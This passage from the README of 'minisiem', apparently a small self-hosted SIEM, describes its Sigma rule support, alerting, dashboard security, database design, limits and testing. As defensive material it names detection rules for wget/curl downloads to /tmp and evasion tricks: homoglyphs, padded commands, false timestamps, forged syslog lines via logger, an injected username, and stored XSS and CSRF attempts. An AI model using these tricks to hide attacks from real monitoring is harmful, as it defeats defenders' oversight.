(If the event came from `collect` or `serve`, also delete `minisiem.source` and `minisiem.sender`.) Real events have names and addresses of people. Replace
them before you put the file into a repository.

A test can also show what a rule does **not** find. One line for the rule about downloads begins with `KNOWN GAP`: `wget -P /tmp` is a download to `/tmp`,
but the rule looks for `/tmp/`. If somebody repairs the rule, this test fails, and he changes it to `true`.

### What is supported

| Part of a rule | |
|---|---|
| Necessary | `title`, `id` (a UUID), `level`, and `logsource` with `detection`, or `correlation` |
| Checked | `name` (only one rule can have it), `status`, `tags` (`attack.t1110.001` becomes the technique of ATT&CK), `taxonomy` (only `sigma`) |
| For people, not checked | `description`, `references`, `author`, `date`, `modified`, `license`, `related`, `falsepositives`, `fields` |
| Conditions | `and`, `or`, `not`, `( )`, `1 of them`, `all of them`, `1 of filter_*`, `all of selection_*` |
| Values | a text, a number, a list, `null` (the field is not there), `*` (any text), `?` (one character) |
| Searches | fields with values, a list of these, or words without a field, which can be anywhere in the event |
| Correlations | `type`, `rules` (names or ids), `group-by`, `timespan` (`s`, `m`, `h`, `d`, at most `30d`), `condition` (`gte` or `gt`), `generate` |

| Modifier | Meaning |
|---|---|
| `contains`, `startswith`, `endswith` | a part of a text |
| `re`, and after it `i`, `m`, `s` | a regular expression for RE2. `i`: capital letters are the same. `m`: `^` and `$` fit at every line. `s`: `.` fits a line break |
| `cased` | capital and small letters are different. Normally, they are the same, but not for `re` |
| `all` | all values must fit, and not only one: `message\|contains\|all` |
| `cidr` | an address in this network |
| `lt`, `lte`, `gt`, `gte` | a smaller or a larger number |
| `exists` | `true` or `false`: is this field in the event? |

Not supported are, for example, `windash`, `base64offset`, `fieldref`, `neq`, and more than one rule in a file. In a correlation, it is `aliases`,
`lt`, `lte`, `eq`, and the types that calculate a sum or an average. "Fewer than five" would be true in each quiet minute, and there is no event that could
start a check.

### Which events a rule looks at

`logsource` is only a short form for conditions. All of its parts must fit. With a category, a rule can use the names that Sigma has
for the fields. Our own names are always possible too.

| Category | Looks at events with | Names of Sigma |
|---|---|---|
| `process_creation` | `event.category: process`, `event.type: start` | `Image`, `CommandLine`, `ProcessId`, `ParentImage`, `ParentCommandLine` |
| `file_event` | `event.category: file`, `event.type: creation` | `Image`, `TargetFilename` |
| `network_connection` | `event.category: network`, `event.type: connection` | `Image`, `SourceIp`, `SourcePort`, `DestinationIp`, `DestinationPort`, `DestinationHostname` |
| `dns` | a `dns.question.name` | `query`, `record_type` |
| `dns_query` | a `dns.question.name` | `Image`, `QueryName` |
| `webserver` | `event.category: web` | `c-ip`, `cs-host`, `cs-method`, `cs-uri-stem`, `cs-user-agent`, `sc-status` |
| `authentication` | `event.category: authentication` | none. This category is not from Sigma |

- The product is `linux`, `macos` or `windows`. It is compared with `host.os.type`. Many programs do not send this field. Their events
  are checked too, because if a rule ignored them, nobody would notice. This can give false alarms.
- The service is `sshd`, `sudo`, `cron` or `auditd`. It is compared with `event.module` and, for syslog, with `process.name`. `honeytrap` and `netsentry` are possible too. They
  are not from Sigma, so another SIEM needs a small change for these rules.

### How an attacker could hide from a rule

| His trick | What minisiem does |
|---|---|
| A text for which a regular expression needs hours, so that all other events wait (*ReDoS*) | RE2 needs a time that grows only with the length of the text. For this, it has no `(?!...)` and no `\1`. Such a rule is an error |
| `curl \` and a line break in the middle of his command | `*` and `?` also fit a line break |
| `CURL`, or the sign for kelvin, U+212A, for a `K` | They are the same, except with `cased` and `re` |
| 32,768 spaces in front of his command, so that it is cut off | One of our rules looks for texts that were cut |
| A user name such as `Failed password for root` | He can choose the middle of the line, but not its beginning. So our rule has `startswith`, and not `contains` |
| Events with a time in the year 1970 | `detect --arrived-since` goes by the time of arrival, which he cannot choose |

**A rule file can be an attack too**, because people copy rules from the internet. So a file has a limit of 1 MB, and aliases are not
allowed, because ten short lines with aliases can become ten gigabytes. Types such as `!!timestamp` are also an error. While testing, I found that one
of them makes the library crash, and then no rule at all would have worked.

**YAML has surprises.** Normally, `no` means *false*, `010` is 8, and `22:22` is 1342. If a name is there twice, the library takes the
last one and forgets the first one. So a rule could look for something else than its author wanted. Here, only `null` has a
meaning, everything else is a text, and the same name twice is an error.

## Alerts

`detect` prints one line for each event. An attack with 200 attempts would be 200 lines, and nobody reads them. `alert update` makes alerts of them. Here,
somebody tries 200 passwords with six users, and one of them is right:

```console
$ python tests/samples.py attack.jsonl attack
$ minisiem add attack.jsonl --db siem.sqlite3
minisiem: 'attack.jsonl': 204 events stored
$ minisiem alert update rules --db siem.sqlite3 | jq -c '[.id, .level, .title, .events]'
minisiem: rules that can be used: 20
minisiem: events checked: 212, alerts with new events: 4
minisiem: alerts that are new or open again: 4
[1,"medium","Download to a folder for temporary files",1]
[2,"medium","Many failed SSH logins from one address",200]
[3,"medium","Failed SSH logins of many users from one address",200]
[4,"high","SSH login after many failed ones",197]
$ minisiem alert list --db siem.sqlite3
minisiem: last 'alert update': 2026-12-31 10:15:30 (UTC). Newer events: 0
ALERT  STATE         LEVEL      EVENTS  LAST SEEN (UTC)       WHAT
    4  open          high          197  2026-12-30 08:19:01   SSH login after many failed ones {"source.ip": "203.0.113.50"}
    3  open          medium        200  2026-12-30 08:18:59   Failed SSH logins of many users from one address {"source.ip": "203.0.113.50"}
    2  open          medium        200  2026-12-30 08:18:59   Many failed SSH logins from one address {"source.ip": "203.0.113.50"}
    1  open          medium          1  2026-12-30 08:15:02   Download to a folder for temporary files {"host.name": "web01.example.com", "user.name": "deploy"}
$ minisiem alert show 4 --db siem.sqlite3 | jq -c '[.event."@timestamp"[11:19], .event."event.outcome", .event."user.name"]' | tail -2
minisiem: alert 4, high: SSH login after many failed ones {"source.ip": "203.0.113.50"}
minisiem: 2026-12-31 10:15:30 open: 'new'
minisiem: events: 197, from 2026-12-30 08:15:44 to 2026-12-30 08:19:01
["08:18:59","failure","admin"]
["08:19:01","success","backup"]
```

So he has the password of `backup`. (Alert 4 has 197 events, because the fifth attempt is the first one that makes "many".) The attacker from the beginning of this page is not
in alert 2. He needed only four attempts, and the limit is five. But alert 1 is about him.

`alert update` only checks what is new. So run it again and again, for example every minute with `cron`, or in a loop as in [the demo](demo/compose.yaml). It writes the alerts that are new or open again to standard
output, one line of JSON for each. Another program can send them to somebody.

### One attack, one alert

An alert is everything that the same rule finds about the same *subject*, until somebody closes it. For a correlation, the subject are the fields in `group-by`. For all other
rules, it is the computer, the user and the address (`host.name`, `user.name`, `source.ip`). If a rule needs other fields, write a correlation with `gte: 1` and the right `group-by`.

This is called *deduplication*, and it is dangerous. An alert that takes in everything can hide the next attack. So it depends on the state:

| State | Meaning | What a new event does |
|---|---|---|
| `open` | nobody has looked at it | goes into this alert |
| `acknowledged` | somebody works on it | goes into this alert. But after more than one day, the alert is `open` again, because he has not seen what happens now |
| `closed` | it is done. This needs a reason (`--why`) | makes a new alert. A closed one never takes in anything |

```console
$ minisiem alert set 2 closed --why "the same attack as alert 4" --db siem.sqlite3
minisiem: alert 2 with 200 events is closed: Many failed SSH logins from one address {"source.ip": "203.0.113.50"}
```

The database itself refuses a second alert about the same subject that is not closed (a `UNIQUE` index). So two programs cannot make it twice, and nobody has to remember it in the code.

### How an attacker could hide from the alerts

| His trick | What minisiem does |
|---|---|
| He makes a flood of events, until the database is full | New events are refused, but alerts are still stored. They have no limit |
| He sends an event from the year 1. "Ten minutes before" is an error in Python, and no rule would work any more | Times are numbers here, so this is only a small number |
| He sends events from 1970, so that his alert is at the end of the list | The list goes by the level and by the number of the alert. He cannot choose them |
| He takes the name `root", "source.ip": "192.0.2.1`, so that his alert looks like another one | The subject is JSON, and in JSON, a quotation mark in a name is escaped |
| He waits until his alert is old, and `prune` deletes it | `prune` only deletes closed alerts. It says how many old ones are not closed |
| Somebody makes a mistake in a rule, and it does nothing for a week | Each rule remembers how far it is. After the repair, it gets the events of this week |

**No alert must not mean that nobody looks.** So `alert list` says when the last update was, and how many events came after it. If there was never one, this
is an error, and not an empty list.

## Dashboard

An alert is work for people. They need a page in a browser, and minisiem must know who they are. Create a user, and start the dashboard:

```console
$ minisiem user add ijlal --role analyst --db siem.sqlite3
tNbpRsDQ8bO1U8xOTEsIw1ie
minisiem: this is the password of 'ijlal'. Nobody can see it a second time
minisiem: 'ijlal' should change it after the first login, so that only he knows it
$ minisiem dashboard --db siem.sqlite3
minisiem: open http://127.0.0.1:8515/ in a browser
```

![The page of one alert: SSH login after many failed ones, with a form for a new state, the history with the name of the person who changed it, and the newest events first](docs/dashboard.png)

Each role may do everything that the one above it may do:

| Role | May |
|---|---|
| `viewer` | see alerts, events and sources, search, and change his own password |
| `analyst` | also change the state of an alert |
| `admin` | also see the audit log, and who has a login |

**No page can create a user or change a role.** This is only possible in the terminal. Who can write to the database file can do everything anyway, and so a hole in the
dashboard cannot make somebody an admin.

**No alert is not always good news.** If `alert update` has not run for ten minutes, or a source does not work, this is in a red box above the alerts.

### One way to every page

All requests go through the same function, `Dashboard._answer` in [`dashboard.py`](src/minisiem/dashboard.py), and it asks these questions in this order:

| Question | If not | Which attack this stops |
|---|---|---|
| Is this the name of our server? | 421 | *DNS rebinding*: the attacker has a website, and lets its name point to `127.0.0.1`. For the browser, the dashboard is then a part of his website |
| Does the page exist in the table `PAGES`? | 404 | A page that somebody forgot to protect. In this table, each page must have a role |
| Does the form come from our own page (`Origin`)? | 403 | *Login CSRF*: another website logs you in with a name that is not yours, and what you do is in the audit log under this name |
| Is there a session, and is the role high enough? | `/login`, 403 | A link that is not on the page can still be typed. The second case is in the audit log |
| Does the form have the token of this session? | 403 | *CSRF*: another website sends a form, and your browser adds your cookie |

I tried these attacks with a real browser. One result surprised me. The cookie has `SameSite=Strict`, so the browser should not send it with a form from somewhere else. For
`evil.example`, this is true. But a page from **another port** of `127.0.0.1` got the cookie, because for `SameSite`, the port does not count. So the cookie alone is not enough, and
only the other two checks stopped it.

### Passwords and sessions

- A password is stored as **Argon2id**, with 64 MB and 3 passes, as RFC 9106 recommends. One guess needs a tenth of a second, also for somebody who has stolen the database.
- 64 MB for each login can also be an attack. So only one password is checked at a time, and at most 20 wait. In a test with 90 logins at once, the whole program never needed more than
  about 120 MB, and the other pages still came in 0.07 seconds.
- After 10 attempts in one minute, an address must wait. The limit is not for the name of the user, or everybody could lock everybody out.
- A wrong name and a wrong password give the same answer, and need the same time. Without a user, minisiem checks the password of nobody.
- A new password needs 15 characters, as NIST SP 800-63B-4 says, and passaudit must not find it easy to guess. There is no rule for digits and symbols.
- The session is a random secret in a cookie that no script can read. The database only has its SHA-256. It ends after 30 minutes without a click, and always after 12 hours. A new role, a
  new password and a removed user work at once, because all of this is read again for each page.

### Hostile text in a page

User names and commands come from attackers. If one of them is `<script>...</script>`, it must not run in the browser of the analyst, because there, it could close alerts in his name.
This is called *stored XSS*. The function `tag()` in [`webpage.py`](src/minisiem/webpage.py) escapes every text that it did not build itself, so nobody has to remember it. And there is a second layer:
the header `Content-Security-Policy` forbids all scripts. The dashboard has none. To test this layer alone, I switched the escaping off. The script was in the page, and Chromium did not run it.

### Who did what

```console
$ minisiem audit --db siem.sqlite3 | jq -c '[.id, .who, .sender, .action, .detail]'
[5,"ijlal","127.0.0.1","search","field=source.ip, value=203.0.113.50"]
[4,"ijlal","127.0.0.1","alert changed","4: open to acknowledged"]
[3,"ijlal","127.0.0.1","login",""]
[2,"","127.0.0.1","login failed","as ijlal"]
[1,"terminal:root","","user added","ijlal as analyst"]
```

- **There is no change without an entry.** Both are in one transaction. If the entry cannot be written, nothing changes, and a search shows nothing.
- `who` is only a name that was proven. So it is empty for a login that failed. If the name does not exist, it is not in the log either, because many people type their password into the wrong field.
- Searches are there too. The events have names and addresses of people, so it must be possible to see who looked for whom.
- The database refuses to change an entry. `prune` can delete old ones, and then writes a new entry about this. The numbers are never used again, so a gap can be seen.

If an alert got new events while you were looking at it, you cannot close it before you have seen them. The form knows how many events were on the page.

### Other people

With only a port, only this computer can open the dashboard. For all others, it wants a certificate, as `serve` does. And it must know the name that people type into the browser:

```console
$ minisiem dashboard --listen 0.0.0.0:8515 --db siem.sqlite3
minisiem: 0.0.0.0 means all addresses of this computer. Which name do people use? Say --name
$ minisiem dashboard --listen 0.0.0.0:8515 --name siem.example.com --db siem.sqlite3
minisiem: other computers can reach 0.0.0.0, and everybody on the way could read the passwords and the events. Use --tls-cert and --tls-key
```

I measured it with 200,000 events, on a small server with two processors:

| | |
|---|---|
| the list of alerts, a search for an address | less than 10 milliseconds |
| an alert with 200,000 events, a search for a word that is in all events | 0.34 seconds |
| a login | 0.13 seconds, most of it for Argon2id |

## Two times

An event has the time when it happened (`@timestamp`) and the time when it arrived (`event.ingested`). The sender chooses the first
one, and he can lie. minisiem writes the second one.

```console
$ minisiem search 'nothing to see' --db siem.sqlite3
{"@timestamp": "2026-12-30T14:03:48.143985Z", "event.module": "web", "source.ip": "203.0.113.9", "user.name": "root\ufffd\u001b[2J", "message": "nothing to see here", "event.ingested": "2026-12-30T14:03:48.143985Z", "minisiem.claimed_time": "2099-01-01T00:00:00.000000Z"}
```

This event said that it is from the year 2099. It would be the first line of every search, for the next 72 years. Nothing can
happen after it arrives, so it gets the time of its arrival, and the false time is in its own field. Five
minutes are allowed, because clocks are never exactly the same.

`prune` looks only at the time of arrival. With the other one, an attacker could send events from 1970, and they
would be deleted the same night.

## The database

One table has the events as JSON, and nobody can change them: a trigger refuses it. A second one is an index of all words
([FTS5](https://www.sqlite.org/fts5.html), a part of SQLite). It works like the index at the end of a book: for each word, it knows
the events. So SQLite does not have to read all of them.

**Deleted must mean gone.** Logs have names and addresses of people, and they may not be kept for ever. But `DELETE` only
marks the place as free, and the bytes stay in the file. SQLite has an option that writes zeros over them
(`secure_delete`). I switched it on, and the deleted name was still there: the index of all words does not
remove a word, it only writes down that it is deleted. After `optimize`, it is gone. One test stores a name, deletes it, and
looks for its bytes in all files.

**A full database refuses new events.** The limit is `--max-mb`, normally 10,000. It could also delete the oldest ones to make
room. But then, an attacker could wash away his traces with a flood of harmless events.

**One place for names in the SQL.** Values are always behind a `?`, so they can never become a part of the command. But SQL
has no `?` for the name of a field. So every name must be in the list of fields before it goes into the SQL.
FTS5 has a small language too (`NOT`, `NEAR`, `user:`), so every search word is put between quotation marks.

I measured it with 1,000,000 generated events (351 MB of JSON), on a small server with two processors:

| | |
|---|---|
| `add` | 130 seconds, 23 MB of memory. The database has 681 MB |
| `search` for a rare word, or for an address, a user or a computer | 0.1 seconds |
| `search` for a field without an index, such as `source.port` | 0.9 seconds |
| `search` for a word that is in all events | 2 seconds |
| `prune` of 532,398 events | 28 seconds. Others can write in between, and search all the time |

And with 200,000 of the events from the example:

| | |
|---|---|
| `detect` with 3 rules | 3.4 seconds, 31 MB of memory |
| `detect` with 100 rules | 59 seconds, 32 MB of memory |

`alert update` with the 7 rules for SSH and downloads, also with 200,000 events, 10 in each second:

| | |
|---|---|
| 10,000 failed logins from 200 addresses, and 190,000 other events | 4 seconds, 29 MB of memory |
| 200,000 failed logins from one address | 12 seconds, 34 MB of memory. This is one alert for each of two rules |
| 100 more events after this | 0.15 seconds |

## Limits

- From a syslog line, it takes the time, the computer, the program and its number. Only the login messages of `sshd` are understood completely. For all other programs, what is
  inside of the message stays text, so `source.ip` is empty.
- In syslog, every user of a computer can write false lines with the name `sshd`: `logger -t sshd "Accepted password for root from ..."`. loghunter knows the real writer only from journald, and minisiem
  does not read its format.
- A line for more than 100 repeated attempts gives 100 events. The real number is in `labels.repeated`.
- `Partial` means that a password or a key was right, and only the second factor is missing. The event is stored, but no rule looks for it.
- The passwords in the honeypot are not copied, but what somebody types into the wrong field is: a password as a user name, or in a command.
- honeytrap gives each visitor another false password, and can see if somebody else uses it. minisiem cannot, because it does not get the passwords.
- netsentry and honeytrap must be on this computer, or somebody must bring their files here. In the demo, they share a folder. `serve` only knows events in our own form.
- netsentry works with finished captures. Between the attack and the alert, somebody must stop the capture and run it.
- If the same report is added twice, its events are there twice. An alert then has more events, but it is still one alert.
- A scan from a whole IPv6 network has no `source.ip`, so no correlation can connect it with other logs.
- The rule for two logs is easy to avoid with another address for each step. And many people behind one address, such as an office, can look like one attacker.
- The demo is for one computer. The images are not signed, and nobody updates them by itself.
- `health` knows sources, and not computers. If ten servers send to one port and one of them is silent, nobody sees it. Give an
  important server its own port.
- With `tcp` in `collect`, there is no answer that an event is stored. What is still on the way when minisiem or the network stops
  is lost, and nobody counts it. Files and `serve` do not have this problem.
- With `serve`, an event can be there twice. If the connection breaks before the answer comes, the program cannot know if its events are
  stored, and must send them again. I killed `serve` six times with `kill -9` while it got 80,000 events: none was lost, and
  100 were there twice.
- One bad line stops its whole request. This cannot happen because of a text from an attacker, but because of a size: if he makes an
  event with more than 1 MB, it is refused with 413. The program that sends it should cut long texts.
- `health` does not know the programs that use `serve`. `key list` shows the last event of each, but nobody gives an alarm.
- A key says which program sends, and not which computer. Who has the key of `web01` can still write `db01` into `host.name`. Compare it
  with `minisiem.source`.
- All programs on this computer have the same address, so one of them can take all 20 places. From the network, somebody with many
  addresses can take all 100, also without a key.
- The counters for `--per-minute` are only in the memory, so they begin again when `serve` starts. A new certificate also
  needs a new start.
- UDP senders can lie about their address, so `allow` is a weak protection there. Nothing is encrypted. An allowed
  computer can also take all 100 places for connections.
- If somebody changes a log with an editor or `sed -i`, it is a new file, and all of its lines are stored again.
- A compressed old file (`.gz`) is not read. If it was compressed before minisiem saw its end, `health` says so.
- With `copytruncate`, `logrotate` itself loses the lines that come between its copy and its cut. In my test, these were 76 of
  20,000. No program can find them, so better use `create`.
- Links are not followed. Write the real path into the settings.
- Between two looks at a file, there is half a second. Somebody who deletes his line in this time has won.
- An unknown field is an error, so events of other ECS programs may need a small change before `add`.
- `add` stores a file again if you use it twice.
- An attacker who knows the rules can stay below them: four attempts, and then a break of ten minutes. Or he uses many addresses, and each one makes one
  attempt. A second correlation with `group-by: user.name` and a longer timespan would find the last one.
- `alert update` runs once. If nobody starts it again, there are no new alerts. `alert list` shows this, but only to somebody who looks.
- With a `closed` alert, the next event in the same window makes a new one at once. This is right for an attack, but a nuisance for a false alarm. Then it is better to
  change the rule.
- An attacker with many addresses can make many alerts. In a test, 20,000 addresses gave 20,000 alerts for one rule. The same is true for user names, in rules without a
  correlation. They have the level of their rule, so they do not cover the worse ones.
- If somebody changes a rule, it does not look at the old events again. Use `detect` for this. A new rule does look at all old events, so it can find
  attacks that are long over.
- If an event arrives late, and the window was complete without it, it can be missing in the alert.
- `value_count` counts `root` and `Root` as two users. On Linux, they are two.
- There is no second factor. Who knows the password is in, and the dashboard cannot see if it was stolen somewhere else.
- The limit for logins is for one address. Somebody with 1,000 addresses has 10,000 attempts in a minute, but minisiem only checks about eight in a second. And while he does
  this, many real logins get the answer 503. Who is logged in does not notice it.
- All programs on this computer have the same address, so one of them can use up the 10 attempts for everybody else here. The same happens behind a proxy: the dashboard only
  sees the address of the proxy.
- A cookie belongs to a name, and not to a port. Without HTTPS, every other web server on `127.0.0.1` that you open gets the cookie too, and could use it.
- With `SameSite=Strict`, a link in a chat always leads to the login page, also if you are logged in. If the browser sent the cookie there, another website could start searches
  in your name, and they would be in the audit log.
- Only searches are in the audit log, and not who has opened which alert. An alert also shows events.
- Who can write to the database file can also change the audit log: he removes the trigger first. It is not signed. The last project of the roadmap has a log with a hash chain.
- `terminal:root` is the user of Linux. If several people use `sudo`, they all have this name.
- If I raise the cost of Argon2id later, an old password keeps the old cost until somebody changes it.
- The dashboard shows the newest 100 events, and has no graphics. It does not load new alerts by itself, so you must press reload.
- Rules need events with the right fields. If a program sends `process.command_line` without `event.category: process`, the rules for
  `process_creation` do not see it, and there is no message.
- `test-rules` is only as good as the events. If I believe something wrong about a log, it is wrong in the rule and in its events, and the test
  passes. Events of a real program are better than invented ones. The events in `rules/` are invented, but those for the honeypot and netsentry have the form of real ones.
- Every search needs an event, but not every value in it. If a search has a list of ten words, one of them is enough for `test-rules`.
- `detect` and `alert update` do not ask if a rule has passed its tests.
- `test-rules` needs a correlation and its rules together, so give it the folder and not one file.
- RE2 is not exactly the same as other programs for regular expressions. `\d` and `\w` know only ASCII, and `$` does not fit in front of a
  line break at the end.
- In a list, `not` with words is dangerous: if a filter looks for the word `backup` anywhere in the event, an attacker writes `backup` into
  his command. Better use a field in a filter.
- A letter can look like another one. `\u0441url` with a Cyrillic letter is not `curl`, and no rule finds it. But no system would start `curl` for
  it either.
- Files that do not end with `.yml` or `.yaml` are ignored in a folder.
- A false time in the past is stored as it is, because old logs are normal. `--since` does not find such an event.
  `--where`, words, and a look at `event.ingested` still do.
- A search finds whole words or their beginning. `asswor` does not find `password`. A word can also be cut in two by an
  invisible character (`pass`, U+200B, `word`), and then `password` does not find it. A phrase can begin in one field and end in the next
  one.
- What was cut off from a long text cannot be found. An attacker can write 32,768 spaces in front of his command. But then,
  `--where minisiem.cut=process.command_line` finds him.
- `prune` trusts the clock of this computer. If the clock is ten years ahead, it deletes everything.
- `prune` cannot delete copies: a backup, a snapshot, or old blocks of an SSD. The file does not get smaller either, but
  the space is used again.
- Who can write to the file can also delete events, and create keys. Nothing is signed. Only the owner can read the database.
- It is made for one computer. SQLite in this mode (WAL) does not work on a network drive.

## Tests

```bash
../../scripts/check.sh 09-minisiem
MINISIEM_CONTAINER=1 .venv/bin/pytest tests/test_demo.py     # also starts the demo. This needs Docker
```

For the other projects, the tests use the real programs and no copies of their output: they run netsentry with the captures from its own tests, and start the HTTP trap of honeytrap and visit it. So if somebody
changes a name there, a test here fails. One test goes the whole way of the demo without Docker. With Docker, others look at the walls: they try to connect from one container to the others, try to write into eight folders, write a
false line into the log of the honeypot, and start everything a second time. CI runs all of them.

The tests kill the program while it writes, fill the database, write from two sides at the same time, and look for deleted
names in the bytes of the files. One test compares 300 searches with a simple loop over all events. It found a real
mistake: words with an accent could not be found if they were in a list, because SQLite returned `caf\u00e9` for `café`.

For the collectors, I used the real programs `logger`, `rsyslog`, `syslog-ng` and `logrotate`. `rsyslog` wrote 20,000 lines, `logrotate` changed
the file 12 times, and I killed minisiem 17 times with `kill -9`. After this, every line was there exactly once. The tests of this project do the same
with a small copy of `logrotate`, because these programs are not on every computer.

For `dashboard`, the tests start the real server too, and use it like a browser without scripts. One of them opens every page of the table `PAGES` without a login, and another one with each
role. The list of who may do what is written in this test a second time, by hand, so nobody can change a role by accident. Others send forms from other websites, change a password while
a thief logs in with the old one, and break the audit log to see that nothing works without it. With a real Chromium, I did the attacks from the section [Dashboard](#dashboard): forms
from `evil.example` and from another port, DNS rebinding, and a frame around the page. I also sent about 4,500 requests with random damage. None of them gave an error 500.

For `serve`, the tests start the real server and attack it: with slow clients, with two lengths in one request, with keys that are
revoked in the middle, and with a full or locked database. Without the four changes in `server.py`, eight of these tests fail. Outside of
the tests, I also sent 1,500 requests with random damage over TLS, and killed the program with `kill -9` while it was storing.

For the rules, I compared minisiem with [pySigma](https://github.com/SigmaHQ/pySigma), the program of the Sigma project: almost
40,000 random rules, and 30 random events for each. Both gave the same answer in all 1,185,570 cases. Then I damaged rule files in 400,000
ways. This found the crash with `!!timestamp`. Now, each of these files gives a rule or an error.

The test events of the rules can be too weak as well. So I changed our three rules in 92 small ways that are still correct Sigma, for example a
letter less in a word. The events noticed 61. Some of the others were real gaps: no event said that it was from Linux, and none
needed the word `/wget`. I added four events and changed two, and now it is 71 of 92. Of the other 21, eight are in the rule for cut command
lines, which has only two events. Six make no difference, because capital and small letters are the same. And seven are details, such as the
space at the end of `Failed password for `. Then I damaged the files with test events in 60,000 ways. None of them crashed it.

For the correlations, I did the same with the SQL that pySigma makes for SQLite: 600 random correlations, and 6 random lists of events for each. minisiem got
the events in another order and in small parts, and pySigma got all at once. Both found the same 17,823 windows. (Three differences are wanted, so I
left them out: pySigma ignores events without the field in `group-by`, it also reports a window at an event without the field that is counted, and an order at events that come after
the last step.) One of the normal tests compares
the windows with a simple loop, and another one shows that the order of arrival makes no difference.

Then I killed `alert update` nine times with `kill -9` while another program added 40,000 events. After this, it had the same alerts with the same events as a run without any
break. I also damaged the three files with correlations in 121,000 ways, and each one gave a rule or an error.

I also broke the code in small ways, to see if a test notices. For the dashboard, users and the audit log, they noticed 561 of 729, and 590 after I had closed the real gaps. The worst one:
a test compared the security headers with the list in the program, so it could never fail. For the correlations and alerts, they noticed 908 of 962. One of the others was a
real gap: after a new rule, a closed alert could have come back, and no test said so. For `test-rules`, they noticed 225 of 245, and two of the others were real
gaps. For the rules, they noticed 808 of 854. For `serve`, it was 426 of 477. For the
collectors, it was 662 of 746, and then I added tests for the real gaps. Before, I did the same with the first part, in 766 small ways. 665 are
noticed. In the first run, it was 640 of 773, and some of the others were real gaps, for example a database that is only half
created. What is left are mostly texts of messages, default values, and changes
that make no difference. And 116,000 events with random damage or hostile text did not crash it, and no event was refused because of a text.
I also compared all names, types and allowed words with the official list of ECS 9.5 (the package `@elastic/ecs`). The tests do not do this,
because they never use the network.
